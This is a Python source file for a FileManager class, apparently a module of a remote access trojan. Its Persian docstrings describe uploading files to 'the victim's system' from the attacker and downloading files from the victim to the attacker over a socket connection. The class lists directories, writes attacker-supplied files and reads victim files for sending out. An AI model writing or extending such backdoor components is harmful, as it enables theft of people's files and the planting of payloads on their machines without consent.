import os
import socket
import json
import sys
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from utils.encrypt import encrypt_message, decrypt_message

class FileManager:
    def __init__(self, socket_connection):
        self.socket = socket_connection
    
    def list_directory(self, path="."):
        """لیست فایل‌های یک دایرکتوری"""
        try:
            files = os.listdir(path)
            result = f"Directory: {os.path.abspath(path)}\n"
            result += "-" * 50 + "\n"
            for f in files:
                full_path = os.path.join(path, f)
                if os.path.isdir(full_path):
                    result += f"[DIR]  {f}\n"
                else:
                    size = os.path.getsize(full_path)
                    result += f"[FILE] {f} ({size} bytes)\n"
            return result
        except Exception as e:
            return f"Error: {e}"
    
    def upload_file(self, filename, data):
        """آپلود فایل به سیستم قربانی (دریافت از مهاجم)"""
        try:
            with open(filename, 'wb') as f:
                f.write(data)
            return f"[+] File uploaded: {filename}"
        except Exception as e:
            return f"Error uploading: {e}"
    
    def download_file(self, filename):
        """دانلود فایل از سیستم قربانی (ارسال به مهاجم)"""
        try:
            if not os.path.exists(filename):
                return f"[-] File not found: {filename}"
            
            with open(filename, 'rb') as f:
                data = f.read()
            return data
        except Exception as e:
            return f"Error downloading: {e}"
        